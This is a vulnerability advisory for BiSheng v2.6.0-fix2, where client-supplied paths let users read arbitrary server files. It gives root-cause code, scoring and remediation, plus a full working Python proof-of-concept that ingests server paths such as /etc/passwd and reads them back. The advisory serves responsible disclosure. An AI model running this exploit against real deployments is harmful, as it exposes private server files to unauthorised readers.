# BiSheng v2.6.0-fix2 file_download local path traversal allows arbitrary file read (CWE-22, CVSS 6.5)

## Summary

BiSheng v2.6.0-fix2 passes caller-supplied file_path and file_url strings to file_download and async_file_download, which treat any string that satisfies os.path.isfile() as a trusted local path and return it without confining it to an allowed directory. An authenticated user who can write to a knowledge base can submit any absolute path (for example a benign marker file) to the knowledge preview endpoint or the file-ingestion endpoints and read the file's bytes back through the preview chunks or the object-storage share URL; files with any extension can be ingested and read back, not only parseable ones. Separately, the unauthenticated /api/v2/filelib/file/{knowledge_id} endpoint accepts the same local path and stores the file, although reading that stored object back requires an authenticated account.

## Details

Affected product: BiSheng (dataelement/bisheng)
Affected version: v2.6.0-fix2 (verified on v2.6.0-fix2, the latest 2.6.x GitHub Release, commit 09b9b4d8, released 2026-08-11; earlier 2.x versions were not dynamically tested)
Component: core file-download helper (core/cache/utils.py) and its knowledge-base ingestion and preview callers
CWE: CWE-22 (primary), CWE-73

ROOT CAUSE

file_download and async_file_download accept a raw string and decide it is a local path solely because os.path.isfile() returns true. They return that path unchanged to the caller:

    src/backend/bisheng/core/cache/utils.py:379-389
    def file_download(file_path: str):
        """download file and return path"""

        # Try processing as a local file first (extracted URL Parameters)
        # If the system mounts a storage volume, remove ? The signature parameters behind it are read directly
        local_candidate = file_path.split('?')[0]
        if os.path.isfile(local_candidate):
            file_name = os.path.basename(local_candidate)
            # Compatible with legacy logic: handles what might be included in the filename md5 Prefix
            file_name = file_name.split('_', 1)[-1] if '_' in file_name else file_name
            return local_candidate, file_name

    src/backend/bisheng/core/cache/utils.py:462-472
    async def async_file_download(file_path: str):
        """download file and return path"""

        # Try processing as a local file first (extracted URL Parameters)
        # If the system mounts the storage volume, this will solve the problem directly
        local_candidate = file_path.split('?')[0]
        if os.path.isfile(local_candidate):
            file_name = os.path.basename(local_candidate)
            # Is it included under processing?md5Logic of (Keep original logic)
            file_name = file_name.split('_', 1)[-1] if '_' in file_name else file_name
            return local_candidate, file_name

There is no realpath or commonpath comparison, no allowed working directory, no extension or content-type check, and no ticket or signature binding the path to the caller. Any existing absolute path passes.

The value is supplied directly by the client. The unauthenticated v2 file-upload endpoint reads file_url from a form field and passes it to the same helper, then ingests the file as the configured default operator:

    src/backend/bisheng/open_endpoints/api/endpoints/filelib.py:269
        file_url: str | None = Form(default=None, description='File URL'),

    src/backend/bisheng/open_endpoints/api/endpoints/filelib.py:289-298
        if file:
            file_name = file.filename
            if not file_name:
                return resp_500(message='file name must be not empty')
            # Cache Local
            file_path = await sync_func_to_async(save_download_file)(file.file, 'bisheng', file_name)
        else:
            file_path, file_name = await async_file_download(file_url)

        loging_user = await get_default_operator_async()

The same helper is reached from the knowledge-base processing path, which uploads the original file to object storage before any parsing:

    src/backend/bisheng/knowledge/domain/services/knowledge_service.py:1353-1354
            # download original file
            filepath, file_name = file_download(file_info.file_path)

    src/backend/bisheng/knowledge/domain/services/knowledge_service.py:1413-1414
            db_file.object_name = KnowledgeUtils.get_knowledge_file_object_name(db_file.id, db_file.file_name)
            minio_client.put_object_sync(bucket_name=minio_client.bucket, object_name=db_file.object_name, file=filepath)

The preview endpoint takes the path from the request body and passes it to async_file_download; the resulting chunks are stored in Redis and returned by the status endpoint:

    src/backend/bisheng/knowledge/api/endpoints/knowledge.py:149-156
    @router.post("/preview")
    async def preview_file_chunk(
        *,
        request: Request,
        login_user: UserPayload = Depends(UserPayload.get_login_user),
        background_tasks: BackgroundTasks,
        req_data: KnowledgeFileProcess,
    ):

    src/backend/bisheng/knowledge/domain/services/knowledge_service.py:917
            file_path = req_data.file_list[0].file_path

    src/backend/bisheng/knowledge/domain/services/knowledge_service.py:938
            filepath, file_name = await async_file_download(file_path)

Reachability: /api/v1/knowledge/preview (knowledge.py:149-168 -> knowledge_service.py:938) and /api/v1/knowledge/process (knowledge.py:249-267 -> knowledge_service.py:1354), knowledge-space file add (knowledge_space.py:431-442 -> knowledge_space_service.py:3440-3444), workstation chat attachments (workstation/domain/services/chat_service.py:1149-1165), and the v2 route (filelib.py:253-296). The v2 router is mounted with no authentication dependency:

    src/backend/bisheng/api/router.py:94
    router_rpc = APIRouter(prefix='/api/v2', )

    src/backend/bisheng/main.py:143-144
        app.include_router(router)
        app.include_router(router_rpc)

The shipped compose publishes the backend on 7860 (docker/docker-compose.yml:86) and the frontend on 3001 (:161); nginx proxies /api to the backend (docker/nginx/conf.d/default.conf:50-56).

WHY THIS IS A VULNERABILITY

We tested and rejected the following alternative explanations:

- "Only server-produced cache paths and object-storage URLs reach this helper." The value is a raw client string: file_url is a Form field on the v2 endpoint, and file_path comes from the request body of the preview and ingestion endpoints. No ticket, signature, or ownership check binds it to the caller. Any existing absolute path passes the os.path.isfile() test.
- "os.path.isfile() is the validation." It checks existence, not location or authorization. It never compares realpath/commonpath against an allowed root, so the entire host filesystem readable by the process becomes the input set. It also acts as an existence oracle: a nonexistent path returns a different error than an existing one.
- "The extension whitelist prevents arbitrary reads." The whitelist in knowledge/rag/base_file_pipeline.py:26-58 gates parsing only (base_file_pipeline.py:119-121 raises 10914 for unknown types). The original file is uploaded to object storage by put_object_sync before parsing (knowledge_service.py:1414), and a parse failure does not delete the object. In the test, a non-whitelisted .bin and /etc/passwd were both accepted and stored; /etc/passwd became a 983-byte object.
- "The reader must be authenticated, so this is intended behavior." Authentication of the reader does not make an arbitrary host path a legitimate input. Any low-privileged user who can create or write a knowledge space or knowledge base can submit the path and obtain the resulting content; the missing control is a filesystem boundary on the input, not authentication of the reader.
- "Preview caching or a pre-existing object explains the result." With cache disabled, and after overwriting then deleting the file inside the backend container, a new upload reflected the new bytes and then was rejected as "not a valid file or url". The read happens against the live container filesystem at request time.
- "The v2 plane is an internal-only integration surface." The shipped compose publishes the backend port and the nginx config proxies /api to it; the v2 router is mounted with no auth dependency, so the file-ingestion endpoint is reachable without credentials wherever the deployment is reachable.

## Proof of Concept

Preconditions:
  - A network-reachable BiSheng v2.6.0-fix2 deployment. The shipped compose publishes the backend on 7860 (docker/docker-compose.yml:86) and the frontend on 3001 (:161); nginx proxies /api to the backend (docker/nginx/conf.d/default.conf:50-56). MinIO is published on 9100 (docker/docker-compose.yml:209-210).
  - A benign marker file readable by the backend process at a known absolute path. The examples use /tmp/bisheng_lfi_marker.txt containing a string such as BISHENG_MARKER_demo. For the preview readback it must have a parseable text extension (.txt is sufficient).
  - The readback cases require an authenticated session token for an account that can write to a knowledge base. Provide it through BISHENG_SESSION_TOKEN and BISHENG_KB_ID; the script reads them from the environment and embeds no credential.
  - The anonymous ingestion cases require a knowledge resource id (BISHENG_ANON_KB_ID) or permission to create one. If neither is supplied, the script creates a knowledge space; set BISHENG_EMBED_MODEL_ID to create a type-0 knowledge base instead. A caller-supplied BISHENG_ANON_KB_ID is never deleted by the script.
  - Optional cases: set BISHENG_BIN_PATH to a non-whitelisted marker on the server (for example /tmp/bisheng_lfi_marker.bin, with content distinct from the .txt marker) to exercise the .bin path; set BISHENG_TEST_PASSWD=1 to exercise /etc/passwd (its bytes are downloaded and hashed, never printed).
  - The share/download readback calls GET /api/v1/knowledge/file_share, which returns data.original_url with the configured MinIO share host stripped. A path-style URL is re-rooted at BISHENG_MINIO_BASE (default http://127.0.0.1:3001, the frontend nginx /bisheng proxy, which forwards /bisheng to minio:9000 with the Host header the presigned URL was signed for). The presigned URL is Host-signed (X-Amz-SignedHeaders=host); using the published MinIO port 9100 sends Host 127.0.0.1:9100 and fails SigV4 with 403 SignatureDoesNotMatch.
  - Tested on v2.6.0-fix2 (commit 09b9b4d8). The shipped compose default image tag is v2.6.0-fix, so pin dataelement/bisheng-backend:v2.6.0-fix2 before reproducing.

Setup:
    export BISHENG_BASE=http://127.0.0.1:7860
    docker exec bisheng-backend sh -c 'printf BISHENG_MARKER_demo > /tmp/bisheng_lfi_marker.txt'
    docker exec bisheng-backend sh -c 'printf BISHENG_BIN_MARKER_demo > /tmp/bisheng_lfi_marker.bin'
    # readback cases:
    export BISHENG_SESSION_TOKEN=<access token of an account with KB write access>
    export BISHENG_KB_ID=<a knowledge base id that account can write to>
    export BISHENG_EXPECTED_MARKER=BISHENG_MARKER_demo
    export BISHENG_BIN_PATH=/tmp/bisheng_lfi_marker.bin
    # create a type-0 knowledge base with embedding model 4, matching the
    # observed Expected result; without this the script creates a type-3 space
    export BISHENG_EMBED_MODEL_ID=4
    # the presigned share URL must be fetched through the nginx /bisheng proxy
    export BISHENG_MINIO_BASE=http://127.0.0.1:3001
    python3 poc_bisheng_lfi.py

  Windows note: use set BISHENG_BASE=http://127.0.0.1:7860 in cmd, or $env:BISHENG_BASE="http://127.0.0.1:7860" in PowerShell. The script defaults to http://127.0.0.1:7860. BISHENG_TARGET_PATH is resolved inside the Linux backend container, so leave it at the container path (the default /tmp/bisheng_lfi_marker.txt); a Windows host path will not pass os.path.isfile() on the server.

Script:

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# PoC — BiSheng v2.6.0-fix2 file_download local path traversal allows arbitrary file read (CWE-22, CVSS 6.5)
# Dynamically verified 2026-11-21 against BiSheng v2.6.0-fix2.

import hashlib
import json
import os
import secrets
import time
import urllib.error
import urllib.parse
import urllib.request

BASE = os.environ.get("BISHENG_BASE", "http://127.0.0.1:7860").rstrip("/")
TARGET = os.environ.get("BISHENG_TARGET_PATH", "/tmp/bisheng_lfi_marker.txt")
TOKEN = os.environ.get("BISHENG_SESSION_TOKEN", "")
KB_ID = os.environ.get("BISHENG_KB_ID", "")
ANON_KB = os.environ.get("BISHENG_ANON_KB_ID", "")
MODEL_ID = os.environ.get("BISHENG_EMBED_MODEL_ID", "")
EXPECTED = os.environ.get("BISHENG_EXPECTED_MARKER", "")
BIN_PATH = os.environ.get("BISHENG_BIN_PATH", "")
TEST_PASSWD = os.environ.get("BISHENG_TEST_PASSWD", "") == "1"
MINIO_BASE = os.environ.get("BISHENG_MINIO_BASE", "http://127.0.0.1:3001").rstrip("/")
TAG = secrets.token_hex(4)

created_kbs = []
created_files = []


def request(method, path, payload=None, form=None, with_auth=False):
    data = None
    headers = {}
    if payload is not None:
        data = json.dumps(payload).encode("utf-8")
        headers["Content-Type"] = "application/json"
    elif form is not None:
        data = urllib.parse.urlencode(form).encode("utf-8")
        headers["Content-Type"] = "application/x-www-form-urlencoded"
    if with_auth and TOKEN:
        headers["Authorization"] = "Bearer " + TOKEN
        headers["Cookie"] = "access_token_cookie=" + TOKEN
    req = urllib.request.Request(BASE + path, data=data, headers=headers, method=method)
    try:
        with urllib.request.urlopen(req, timeout=60) as resp:
            return resp.status, resp.read()
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read()
    except urllib.error.URLError as exc:
        return -1, repr(exc).encode("utf-8")


def fetch(url):
    req = urllib.request.Request(url, method="GET")
    try:
        with urllib.request.urlopen(req, timeout=60) as resp:
            return resp.status, resp.read()
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read()
    except urllib.error.URLError as exc:
        return -1, repr(exc).encode("utf-8")


def parse(raw):
    try:
        return json.loads(raw.decode("utf-8", "replace"))
    except Exception:
        return {}


def show(label, status, raw, limit=400):
    print("[*] %s -> HTTP %s" % (label, status))
    print("    " + raw.decode("utf-8", "replace")[:limit].replace("\n", " "))


def create_kb(name):
    if MODEL_ID:
        status, raw = request("POST", "/api/v2/filelib/",
                              payload={"name": name, "type": 0, "model": int(MODEL_ID)})
    else:
        status, raw = request("POST", "/api/v2/filelib/",
                              payload={"name": name, "type": 3})
    show("anonymous v2 create " + name, status, raw)
    body = parse(raw)
    kb_id = body.get("kb_id") or (body.get("data") or {}).get("id")
    if kb_id:
        created_kbs.append(kb_id)
    return kb_id


def upload_path(kb_id, local_path):
    status, raw = request("POST", "/api/v2/filelib/file/%s" % kb_id,
                          form={"file_url": local_path})
    show("anonymous upload of " + local_path, status, raw)
    data = parse(raw).get("data") or {}
    file_id = data.get("id") if isinstance(data, dict) else None
    if file_id:
        created_files.append(file_id)
    return file_id, data


def share_readback(file_id):
    # GET /api/v1/knowledge/file_share -> presigned original_url -> bytes.
    if not (TOKEN and file_id):
        print("[*] share readback skipped: needs BISHENG_SESSION_TOKEN and a file id")
        return None
    status, raw = request("GET", "/api/v1/knowledge/file_share?file_id="
                          + urllib.parse.quote(str(file_id)), with_auth=True)
    body = parse(raw)
    url = (body.get("data") or {}).get("original_url") if isinstance(body, dict) else None
    print("[*] file_share(file_id=%s) -> HTTP %s" % (file_id, status))
    print("    original_url: " + str(url)[:160])
    if not url:
        return None
    if not url.startswith("http"):
        url = MINIO_BASE + url
    status, data = fetch(url)
    if status != 200:
        print("    download -> HTTP %s" % status)
        return None
    print("    downloaded %d bytes, sha256 %s"
          % (len(data), hashlib.sha256(data).hexdigest()))
    return data


print("[*] server-side target path: " + TARGET)
print("[*] create a benign marker on the server first, for example:")
print("    docker exec bisheng-backend sh -c 'printf BISHENG_MARKER_demo > %s'" % TARGET)

# Case A: unauthenticated ingestion of an arbitrary local path, then an
# authenticated share/download readback of the stored object.
if ANON_KB:
    anon_kb = ANON_KB
    print("[*] A0 caller-supplied knowledge resource %s; it will not be deleted" % ANON_KB)
else:
    anon_kb = create_kb("lfi" + TAG)

if anon_kb:
    file_id, data = upload_path(anon_kb, TARGET)
    print("    A2 file_id=%s object_name=%s"
          % (file_id, data.get("object_name") if isinstance(data, dict) else None))
    payload = share_readback(file_id)
    if payload is not None:
        print("    A4 readback: " + payload.decode("utf-8", "replace")[:200])
        if EXPECTED:
            print("    A4 marker match: %s" % (EXPECTED.encode("utf-8") in payload))

    missing = TARGET + ".does_not_exist"
    status, raw = request("POST", "/api/v2/filelib/file/%s" % anon_kb,
                          form={"file_url": missing})
    show("A3 negative control (nonexistent path)", status, raw)

# Case B: authenticated readback through the knowledge preview endpoint.
if TOKEN and KB_ID:
    status, raw = request("POST", "/api/v1/knowledge/preview",
                          payload={"knowledge_id": int(KB_ID),
                                   "file_list": [{"file_path": TARGET}],
                                   "cache": False},
                          with_auth=True)
    show("B1 authenticated preview submit", status, raw)
    preview_id = (parse(raw).get("data") or {}).get("preview_file_id")
    for _ in range(30):
        if not preview_id:
            break
        time.sleep(2)
        status, raw = request("GET", "/api/v1/knowledge/preview/status?preview_file_id="
                              + urllib.parse.quote(str(preview_id)), with_auth=True)
        state = (parse(raw).get("data") or {})
        if state.get("status") in ("completed", "error"):
            inner = state.get("data") or {}
            chunks = inner.get("chunks") or []
            print("[*] B2 preview status: %s, chunks: %d"
                  % (state.get("status"), len(chunks)))
            text = "".join(c.get("text", "") for c in chunks if isinstance(c, dict))
            print("    readback: " + text[:200])
            if EXPECTED:
                print("    marker match: %s" % (EXPECTED in text))
            break
else:
    print("[*] B skipped: set BISHENG_SESSION_TOKEN and BISHENG_KB_ID for the readback case")

# Case C: a non-whitelisted extension (.bin) is ingested and read back byte-exact.
if BIN_PATH:
    bin_kb = create_kb("lfi" + TAG + "bin")
    if bin_kb:
        file_id, data = upload_path(bin_kb, BIN_PATH)
        print("    C1 file_id=%s object_name=%s"
              % (file_id, data.get("object_name") if isinstance(data, dict) else None))
        payload = share_readback(file_id)
        if payload is not None:
            print("    C2 readback: " + payload.decode("utf-8", "replace")[:120])
else:
    print("[*] C skipped: set BISHENG_BIN_PATH to a non-whitelisted marker on the server")

# Case D: /etc/passwd is accepted and stored (metadata only; bytes hashed, not printed).
if TEST_PASSWD:
    passwd_kb = create_kb("lfi" + TAG + "passwd")
    if passwd_kb:
        file_id, data = upload_path(passwd_kb, "/etc/passwd")
        print("    D1 file_id=%s object_name=%s"
              % (file_id, data.get("object_name") if isinstance(data, dict) else None))
        payload = share_readback(file_id)
        if payload is not None:
            print("    D2 stored %d bytes, sha256 %s (contents not printed)"
                  % (len(payload), hashlib.sha256(payload).hexdigest()))
else:
    print("[*] D skipped: set BISHENG_TEST_PASSWD=1 to ingest /etc/passwd")

# Cleanup: remove only the files and knowledge resources this script created.
print("[*] cleanup")
for file_id in created_files:
    request("DELETE", "/api/v2/filelib/file/%s" % file_id)
for kb_id in created_kbs:
    request("DELETE", "/api/v2/filelib/%s" % kb_id)
print("    deleted script-created files: %s" % (created_files or "none"))
print("    deleted script-created knowledge resources: %s" % (created_kbs or "none"))
if ANON_KB:
    print("    caller-supplied knowledge resource %s was left untouched" % ANON_KB)
```

Expected result (the values below were observed in the internal 2026-11-21 reverify run on v2.6.0-fix2; the script above reproduces the upload and share-readback steps when BISHENG_MINIO_BASE is the nginx /bisheng origin, and a fresh run may return different row ids. The historical probes fetched the presigned URL from the backend-internal http://minio:9000 endpoint; the embedded script uses the nginx :3001 proxy. Both send Host minio:9000, so the downloaded bytes are the same):
  - Anonymous create returned HTTP 201 with kb_id 35; the anonymous upload of a 35-byte marker returned HTTP 200 with file_id 35 and object_name original/35.txt. (Cases A0 and A2.)
  - GET /api/v1/knowledge/file_share?file_id=35 returned a presigned original_url; fetched from the backend-internal minio:9000 endpoint (the embedded script uses the nginx /bisheng proxy; both send Host minio:9000), the downloaded bytes equalled the 35-byte marker (SHA-256 67a189c9...). (Case A4.)
  - The authenticated preview returned status completed with exactly one chunk whose text equals the marker. (Case B.)
  - A non-whitelisted 33-byte .bin was accepted anonymously (file_id 36, object_name original/36.bin) and read back byte-exact through the backend-internal minio:9000 share URL (SHA-256 1f1fbfe3...). (Cases C1/C2.)
  - A nonexistent path returned business status_code 500 "File path ... is not a valid file or url" and created no row or object. (Case A3.)
  - /etc/passwd (exists, non-whitelisted) was accepted and stored as original/37.passwd (983 bytes); the parse step returned 10914, and the content was never printed. (Case D.)
  - Independent adversarial rerun (KB 38-40 plus file 41 under KB 38): a 42-byte marker (SHA-256 5277837e...) matched on both the backend-internal minio:9000 share download and the preview chunk; after the container file was overwritten with new content, a new upload reflected the new bytes; after it was deleted, the same request was rejected.
  - The byte counts and SHA-256 values above are from the 2026-11-21 markers. The demo markers in Setup are 19 bytes (BISHENG_MARKER_demo) and 23 bytes (BISHENG_BIN_MARKER_demo), so a fresh run returns those lengths and different hashes; the expected byte count equals the marker file's size.
  - Cleanup restored the baseline: knowledge=0, knowledgefile=0, chatmessage=0, recallchunk=0, user=1, auditlog=10 with the same id set, and no original/* objects remained.

Cleanup: The script deletes only the files and knowledge resources it created: files through DELETE /api/v2/filelib/file/{file_id} and knowledge resources through DELETE /api/v2/filelib/{knowledge_id}. If a step raises before the cleanup calls, run the cleanup block manually. A knowledge resource supplied through BISHENG_ANON_KB_ID is never deleted; the files the script uploaded into it are still removed individually. The preview case stores only a temporary Redis preview entry that expires and creates no object. Confirm the test resources are gone through the API (GET /api/v2/filelib/) or the database (knowledge and knowledgefile rows), and confirm object storage has no original/* objects for the test ids. Remove the benign marker files from the backend container when finished.

## Impact

Vulnerability class: improper limitation of a pathname to a restricted directory and external control of a file name or path (CWE-22, CWE-73), leading to arbitrary local file read by the backend process.

Who is affected: deployments that expose the knowledge-base preview and file ingestion endpoints. Any authenticated user with write access to a knowledge base or knowledge space can submit an arbitrary local path and read the resulting content; the v2 file-ingestion endpoint accepts the same path without authentication. In our tested deployment the backend process ran as uid 0, and the shipped backend image sets no USER directive, so files readable by root are in scope.

Attacker capabilities:
  - Read the content of any local file the backend can read, subject to the parseable-extension list on the preview route, through the preview chunks.
  - Ingest a local file of any extension through the file-ingestion endpoints and read it back byte-exact through the nginx /bisheng share URL (or the backend-internal minio:9000 endpoint), provided the readback base matches the presigned Host.
  - Use the unauthenticated v2 file-ingestion endpoint to copy arbitrary local files into object storage without an account; reading the stored object back requires an authenticated account.
  - Distinguish existing from nonexistent paths through the error message.

CVSS 3.1: 6.5 (Medium) - CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N
  AV:N  the endpoints are reachable over the network (backend 7860 and nginx /api proxy in the shipped compose)
  AC:L  a single request with an existing absolute path succeeds; no special conditions
  PR:L  the readback requires an authenticated low-privileged account that can write to a knowledge base; the ingestion route alone needs no account
  UI:N  no other user interaction is required
  S:U   the API and the container filesystem are treated as one deployment scope
  C:H   arbitrary files readable by the backend process can be disclosed
  I:N   the read copies an existing file; it does not modify stored data
  A:N   the attack does not stop the service

Alternative scoring:
  - If the unauthenticated v2 ingestion plus the unauthenticated retrieve readback is counted, PR:N gives CVSS 3.1 7.5 (High) (CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N); a working embedding model is required, and our 2026-11-21 run did not complete that leg, so it is not the primary score.
  - If the host filesystem is treated as a separate security scope, S:C gives CVSS 3.1 7.7 (High) (CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:N/A:N).
  - If copying arbitrary local files into object storage is counted as an integrity impact, I:L gives CVSS 3.1 7.1 (High) (CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:L/A:N).

S:U/S:C note: the primary uses S:U because the application and the container filesystem are managed as one deployment; S:C is listed as an alternative for deployments where the host filesystem is a distinct security scope.

## Affected products

| Field | Value |
|------|------|
| **Vendor** | `dataelement` |
| **Product** | `BiSheng` (`dataelement/bisheng`) |
| **Affected versions** | `2.6.0-fix2` (verified; commit `09b9b4d8`, GitHub Release 2026-08-11). Earlier 2.x versions were not dynamically tested. |
| **Patched versions** | None identified within the tested 2.6.x scope; v3.0.x was not tested for this issue. |

The current default-branch `SECURITY.md` (September 2026) lists 3.0.x as the current release line and states that 2.6.x receives critical fixes only. The v2.6.0-fix2 tag itself ships a November 2024 `SECURITY.md` (14 business days, a 90-day window, and an "All other versions" unsupported table); the current default-branch policy is the one displayed on the project's private report form and is the policy this report is filed under.

The 2.6.x line receives critical fixes only; this report is provided for the maintainers' assessment and does not assert a backport obligation.

## Severity

| Field | Value |
|------|------|
| **Severity** | `Medium` |
| **Vector string** | `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N` |
| **Score** | `6.5` |

Computed with the official FIRST CVSS v3.1 formula: ISS = 1-(1-0.56)(1-0.00)(1-0.00) = 0.560000; Impact (S:U) = 6.42 x 0.560000 = 3.595200; Exploitability = 8.22 x 0.85 x 0.77 x 0.62 x 0.85 = 2.835255; Base = roundup(3.595200 + 2.835255) = 6.5.

## Remediation

1. Stop accepting a raw client-side path. Pass a server-issued file identifier or signed ticket and resolve it server-side to a stored object.
2. If local paths must be accepted, resolve realpath and require commonpath to be inside an explicit cache directory; reject absolute paths, "..", and symlinks that escape it.
3. Enforce the extension and content-type allowlist at ingestion, and delete the stored object when parsing fails so a failed parse cannot leave readable bytes behind.
4. Add object-level authorization that binds each ingested file to the caller's knowledge resource, and reject cross-resource ingestion.
5. Run the backend as a non-root user with a read-only filesystem outside its cache and data directories until the fix ships.
6. Add an authentication dependency to the /api/v2 router and stop executing anonymous requests as the default operator.

## Weaknesses

| # | CWE | Name | Rationale |
|:--:|------|------|-----------|
| 1 (primary) | CWE-22 | Improper Limitation of a Pathname to a Restricted Directory | Primary weakness: the root cause described in Details. |
| 2 | CWE-73 | External Control of File Name or Path | Secondary classification supported by the same chain. |

## Timeline

| Date | Event |
|------|-------|
| 2026-11-21 | Dynamically verified against v2.6.0-fix2 |
| 2026-11-25 | Reported privately to the vendor (GitHub Security Advisory GHSA-cmgj-4gp8-282q) |
| 2026-12-10 | This advisory published (vendor's 10-business-day response window expired 2026-12-09 with no response) |
| 2026-12-10 | Reported to the vendor (public GitHub issue [#2951](https://github.com/dataelement/bisheng/issues/2951)) |

## Credit

Discovered and documented by Yongbo Yu ([ybyu-ieu](https://github.com/ybyu-ieu)).
